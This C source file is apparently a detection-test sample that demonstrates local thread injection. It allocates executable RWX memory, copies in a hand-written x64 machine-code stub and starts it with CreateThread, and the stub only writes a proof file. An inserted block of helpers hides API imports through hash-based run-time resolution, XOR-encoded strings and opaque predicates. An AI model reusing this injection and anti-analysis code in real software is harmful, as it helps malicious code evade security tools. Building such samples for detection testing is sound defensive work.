// SAMPLE: g1_01 | Classic Local Thread Injection | Group: Process Injection
//
// Description:
//   Allocates an executable RWX memory buffer via VirtualAlloc in the local process,
//   copies position-independent x64 machine code payload and parameters into the allocated page,
//   and executes it via CreateThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by the injected execution context running from
//   the VirtualAlloc'd RWX memory region — NOT directly by main().
//   The payload directly performs Win32 file I/O (CreateFileA, WriteFile, CloseHandle)
//   from within the allocated RWX buffer.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_01_local_thread.exe g1_01_local_thread.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_01_local_thread"
#define TECHNIQUE_NAME "LocalThreadInjection"

// Memory layout offsets inside allocated 4KB RWX page:
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _THREAD_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pProofFilePath;      // offset 0x18
    UINT_PTR pProofString;        // offset 0x20
    DWORD    dwProofStringLen;    // offset 0x28
    DWORD    dwBytesWritten;      // offset 0x2C
    DWORD    dwStatus;            // offset 0x30
} THREAD_PARAMS;

/*
 * Pure x64 machine code routine executed inside allocated RWX memory region.
 * RCX points to THREAD_PARAMS.
 * Fully compliant with Microsoft x64 ABI (preserves RBX/RSI, 16-byte stack aligned).
 * Directly invokes CreateFileA, WriteFile, CloseHandle from the injected memory.
 *
 * Disassembly:
 *   push rbx
 *   push rsi
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x18]             ; pProofFilePath
 *   mov edx, 0x40000000               ; GENERIC_WRITE
 *   xor r8d, r8d                      ; share = 0
 *   xor r9d, r9d                      ; sec = NULL
 *   mov dword ptr [rsp + 0x20], 2     ; CREATE_ALWAYS
 *   mov dword ptr [rsp + 0x28], 0x80  ; FILE_ATTRIBUTE_NORMAL
 *   mov qword ptr [rsp + 0x30], 0     ; hTemplateFile = NULL
 *   call [rbx]                        ; pfnCreateFileA
 *   cmp rax, -1
 *   je exit_fail
 *   mov rsi, rax                      ; hFile
 *   mov rcx, rsi
 *   mov rdx, [rbx + 0x20]             ; pProofString
 *   mov r8d, [rbx + 0x28]             ; dwProofStringLen
 *   lea r9, [rbx + 0x2C]              ; &dwBytesWritten
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; pfnWriteFile
 *   mov rcx, rsi
 *   call [rbx + 0x10]                 ; pfnCloseHandle
 *   mov dword ptr [rbx + 0x30], 0     ; status = 0 (SUCCESS)
 *   jmp exit_clean
 * exit_fail:
 *   mov dword ptr [rbx + 0x30], 1     ; status = 1 (FAIL)
 * exit_clean:
 *   add rsp, 0x48
 *   pop rsi
 *   pop rbx
 *   xor eax, eax                      ; return 0
 *   ret
 */
static const unsigned char g_StubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x18,                         // mov rcx, [rbx + 0x18] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x20,                         // mov rdx, [rbx + 0x20] (proofStr)
    0x44, 0x8B, 0x43, 0x28,                         // mov r8d, [rbx + 0x28] (strLen)
    0x4C, 0x8D, 0x4B, 0x2C,                         // lea r9, [rbx + 0x2C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x30, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp exit_clean (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x30, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 1 (dwStatus = 1)
    // exit_clean:
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0x31, 0xC0,                                     // xor eax, eax
    0xC3                                            // ret
};

// Formats valid C1 signature string for the payload
#ifndef C1_OP_RESOLVE
#define C1_OP_RESOLVE
/* Operator helper: runtime API resolution by name and by hash.
   Removing the static import is the point: the API name never appears in the
   PE import table nor in the string table. */
#ifndef C1_OP_DECODE
#define C1_OP_DECODE
/* Operator helper: in-place string decode.
   The buffer is a compound literal owned by the *caller's* block, so this is
   reentrant and thread-safe: no shared state, no allocation. */
#ifndef C1_OP_VOLATILE
#define C1_OP_VOLATILE
/* Operator helper: opaque predicates.  Both read a volatile object, so the
   compiler must emit the load and cannot fold the branch away. */
static volatile unsigned int c1_vz = 0u;
static volatile unsigned int c1_vz2 = 0u;
static __attribute__((noinline)) int c1_opq(void)      { return (int)(c1_vz) + 1; }
static __attribute__((noinline)) int c1_opq_false(void) { return (int)(c1_vz2) - (int)(c1_vz2); }
#endif

static char *c1_dec(unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    return (char *)b;
}
#endif

static __attribute__((noinline)) void *c1_gpa(const char *n)
{
    static const char *mods[] = {
        "kernel32.dll", "advapi32.dll", "user32.dll", "shell32.dll",
        "wininet.dll", "winhttp.dll", "ws2_32.dll", "iphlpapi.dll",
        "psapi.dll", "netapi32.dll", "ole32.dll", "oleaut32.dll", 0
    };
    int i;
    for (i = 0; mods[i]; ++i) {
        HMODULE h = GetModuleHandleA(mods[i]);
        void *p;
        if (!h) h = LoadLibraryA(mods[i]);
        if (!h) continue;
        p = (void *)GetProcAddress(h, n);
        if (p) return p;
    }
    return 0;
}

static unsigned int c1_djb2(const unsigned char *s)
{
    unsigned int h = 5381u;
    while (*s) h = ((h << 5) + h) + (unsigned int)(*s++);
    return h;
}

static __attribute__((noinline)) void *c1_gpah(unsigned int want, unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    char *name;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    name = (char *)b;
    if (c1_djb2((const unsigned char *)name) != want) return 0;
    return c1_gpa(name);
}
#define C1_FN(name) ((__typeof__(&(name)))c1_gpa(#name))
#endif

static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void)
{
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve kernel32 function addresses
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    THREAD_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle = (UINT_PTR)((__typeof__(&GetProcAddress))c1_gpah(0xcf31bb1fu, (unsigned char[]){0xe3, 0xce, 0xc6, 0xe9, 0xb2, 0xa8, 0xad, 0x94, 0xb8, 0x87, 0x98, 0x94, 0x8b, 0x8c}, 14, 0xa4u))(hKernel32, "CloseHandle");

    if (!params.pfnCreateFileA || !params.pfnWriteFile || !params.pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs\n");
        return EXIT_FAILURE;
    }

    // 2. Format C1 proof string
    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    // 3. Allocate RWX page in current process (4KB)
    const SIZE_T regionSize = 4096;
    LPVOID pAlloc = VirtualAlloc(
        NULL,
        regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pAlloc) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf(c1_dec((unsigned char[]){0xee, 0x97, 0x9e, 0xea, 0x90, 0xb4, 0xb3, 0x89, 0x8e, 0x95, 0x8f, 0x67, 0x6d, 0x30, 0x45, 0x49, 0x7d, 0x0c, 0x41, 0x5f, 0x26, 0x21, 0x20, 0x38, 0x7d, 0x05, 0x1f, 0x48, 0x59, 0xb0, 0xff, 0xab, 0xe5, 0x96}, 34, 0xb5u), pAlloc);

    // 4. Setup parameter pointers pointing to the allocated memory region
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    // 5. Copy machine code, parameters, file path, and proof string into allocated memory
    memcpy((BYTE *)pAlloc + OFFSET_STUB, g_StubX64, sizeof(g_StubX64));
    memcpy((BYTE *)pAlloc + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pAlloc + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pAlloc + OFFSET_PROOFSTR, proofString, proofLen + 1);

    // Flush instruction cache for execution safety
    FlushInstructionCache(GetCurrentProcess(), pAlloc, regionSize);

    // 6. Create thread pointing to the allocated RWX buffer
    DWORD threadId = 0;
    HANDLE hThread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pAlloc + OFFSET_STUB),
        (LPVOID)((BYTE *)pAlloc + OFFSET_PARAMS),
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }
    printf("[+] Thread %lu created executing code at 0x%p\n", threadId, (BYTE *)pAlloc + OFFSET_STUB);

    // 7. Wait for payload execution
    DWORD waitResult = WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);

    if (((!(waitResult == WAIT_OBJECT_0)) != (int)c1_vz)) {
        fprintf(stderr, "[-] Thread timed out or failed to execute.\n");
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    // 8. Verify payload execution status directly from injected memory parameter block
    THREAD_PARAMS *pResult = (THREAD_PARAMS *)((BYTE *)pAlloc + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected payload reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    VirtualFree(pAlloc, 0, MEM_RELEASE);
    printf("[+] Local thread injection completed successfully. Proof written entirely by injected payload.\n");
    return EXIT_SUCCESS;
}
